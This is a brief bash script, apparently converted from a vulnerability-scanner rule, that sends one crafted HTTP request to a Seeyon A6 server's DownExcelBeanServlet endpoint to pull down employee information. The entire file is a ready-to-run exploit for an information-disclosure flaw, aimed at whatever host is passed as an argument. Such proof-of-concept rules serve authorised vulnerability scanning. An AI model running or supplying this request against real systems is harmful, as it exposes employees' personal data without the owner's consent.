#!/bin/bash
# Converted from pocs\seeyon-a6-employee-info-leak.yml


echo "Using ./bin/httpie.exe to run rule poc10..."
./bin/httpie.exe GET "$1/yyoa/DownExcelBeanServlet?contenttype=username&contentvalue=&state=1&per_id=0"
